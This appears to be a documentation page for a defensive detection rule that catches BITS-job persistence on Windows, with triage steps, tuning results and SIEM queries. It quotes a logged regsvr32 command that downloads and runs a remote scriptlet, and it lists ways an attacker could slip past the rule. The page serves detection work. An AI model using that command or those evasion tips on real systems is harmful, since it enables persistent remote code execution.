<!-- Made by `ruleproof convert` from rules/, cases/, queries/ and results/. Do not edit by hand. -->
[RuleProof](../../README.md) / [All 16 rules](README.md)

# BITS job starts a program

BITS is the Windows service that downloads updates in the background. A download job can start a program when it ends. Attackers make a job that never ends properly, so Windows keeps starting their program again, even after a restart.

| ATT&CK | Severity | First lab | Second lab | Alerts on normal machines |
|---|---|---|---|---|
| [T1197](https://attack.mitre.org/techniques/T1197/) BITS Jobs | High | 3 recordings | no attack to test | 0 on seven machines |

> [!NOTE]
> Written in round two, after the locked test. All seven normal machines were used to tune it, so its alert count is not a test on new machines.

## The alert

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="../images/rules/bits-job-persistence-dark.png">
  <img width="600" src="../images/rules/bits-job-persistence-light.png" alt="Windows event 1 from IEWIN7, with the parts that give the attack away marked in yellow. The same record is below as text.">
</picture>

There are two moments to catch. First bitsadmin attaches the program to the job. Later the Windows service itself starts it, so the process tree no longer leads back to the attacker.

The BITS service starts regsvr32, which downloads a script from the internet and runs it.

<details>
<summary>The same record as text</summary>

```
Channel            Microsoft-Windows-Sysmon/Operational
EventID            1
Computer           IEWIN7
RecordID           17287
Time               2019-05-13T18:03:19.6814780Z
Image              C:\Windows\System32\regsvr32.exe
CommandLine        /u /s /i:https://raw.githubusercontent.com/3gstudent/SCTPersistence/master/calc.sct scrobj.dll
ParentImage        C:\Windows\System32\svchost.exe
ParentCommandLine  C:\Windows\system32\svchost.exe -k netsvcs
```

From `sysmon_1_persist_bitsjob_SetNotifyCmdLine.evtx`.

</details>

## What to do first

1. Which program was started, and does its command line contain a web address?
2. List the jobs with bitsadmin /list /allusers /verbose. It shows the command and the download address.
3. Read the Bits-Client/Operational log to see who created the job and when.
4. On older systems, check first whether a scheduled task explains it. The parent is the same.
5. Save the job list as evidence before you cancel the job.

## How an attacker avoids it

- Use a program that is not on the list, on an older Windows without the service name.
- Use the job only to download, without starting anything.
- Hide behind a service host with the extra -p option, which older low-memory machines use. The rule does not cover it.

## The rule

```yaml
logsource:
    product: windows
    category: process_creation
detection:
    bitsadmin:
        CommandLine|contains: 'SetNotifyCmdLine'
    shared_service_host:
        ParentCommandLine|endswith: 'svchost.exe -k netsvcs'
    bits_service_host:
        ParentCommandLine|contains: '-s BITS'
    script_or_shell:
        Image|endswith:
            - '\cmd.exe'
            - '\powershell.exe'
            - '\regsvr32.exe'
            - '\rundll32.exe'
            - '\mshta.exe'
            - '\wscript.exe'
            - '\cscript.exe'
    condition: bitsadmin or bits_service_host or (shared_service_host and script_or_shell)
```

[Open the full rule](../../rules/next/bits-job-persistence.yml)

Many Windows services share the same parent process, so the first draft alerted on Windows Update, scheduled tasks and the administrator prompt. Newer Windows versions write the service name on the command line. When it is missing, the final rule accepts only shells and script tools.

All false alerts went away and every known attack stayed. But the second lab has no attack of this kind, so it is only tested on recordings the rule was written for.

<details>
<summary>The first draft</summary>

```yaml
logsource:
    product: windows
    category: process_creation
detection:
    service_host:
        ParentCommandLine|contains: 'svchost.exe -k netsvcs'
    bitsadmin:
        CommandLine|contains: 'SetNotifyCmdLine'
    condition: service_host or bitsadmin
```

</details>

## Results

| Normal machine | Used for | Events checked | Alerts |
|---|---|---:|---:|
| Windows 10 | tuning | 2,215 | 0 |
| Server 2022, domain controller | tuning | 3,759 | 0 |
| Server 2022 | tuning | 1,274 | 0 |
| Windows 7 | tuning | 659 | 0 |
| Windows 11 | tuning | 2,246 | 0 |
| Windows 11, from 2023 | tuning | 2,323 | 0 |
| Server 2022 on Azure | tuning | 2,617 | 0 |

**Found in the first lab**

- `PanacheSysmon_vs_AtomicRedTeam01.evtx`, records 3661, 3662
- `exec_sysmon_1_7_jscript9_defense_evasion.evtx`, record 18851
- `sysmon_1_persist_bitsjob_SetNotifyCmdLine.evtx`, records 17286, 17287

**Found in the second lab**

The second lab uses BITS only to download a file, which this rule is not made to find.

## In your SIEM

<details>
<summary>Elasticsearch, tested on 339,711 events</summary>

```lucene
winlog.channel:Microsoft\-Windows\-Sysmon\/Operational AND (event.code:1 AND (process.command_line:*SetNotifyCmdLine* OR process.parent.command_line:*\-s\ BITS* OR (process.parent.command_line:*svchost.exe\ \-k\ netsvcs AND (process.executable:(*\\cmd.exe OR *\\powershell.exe OR *\\regsvr32.exe OR *\\rundll32.exe OR *\\mshta.exe OR *\\wscript.exe OR *\\cscript.exe)))))
```

</details>

<details>
<summary>Splunk, converted but not run</summary>

```spl
source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 (CommandLine="*SetNotifyCmdLine*" OR ParentCommandLine="*-s BITS*" OR (ParentCommandLine="*svchost.exe -k netsvcs" (Image IN ("*\\cmd.exe", "*\\powershell.exe", "*\\regsvr32.exe", "*\\rundll32.exe", "*\\mshta.exe", "*\\wscript.exe", "*\\cscript.exe"))))
```

</details>

<details>
<summary>Microsoft Defender XDR, converted but not run</summary>

```kusto
DeviceProcessEvents
| where ProcessCommandLine contains "SetNotifyCmdLine" or InitiatingProcessCommandLine contains "-s BITS" or (InitiatingProcessCommandLine endswith "svchost.exe -k netsvcs" and (FolderPath endswith "\\cmd.exe" or FolderPath endswith "\\powershell.exe" or FolderPath endswith "\\regsvr32.exe" or FolderPath endswith "\\rundll32.exe" or FolderPath endswith "\\mshta.exe" or FolderPath endswith "\\wscript.exe" or FolderPath endswith "\\cscript.exe"))
```

</details>

---

Previous: [PsExec, even when renamed](psexec-named-pipe.md). Next: [LSASS memory access](lsass-memory-access.md).
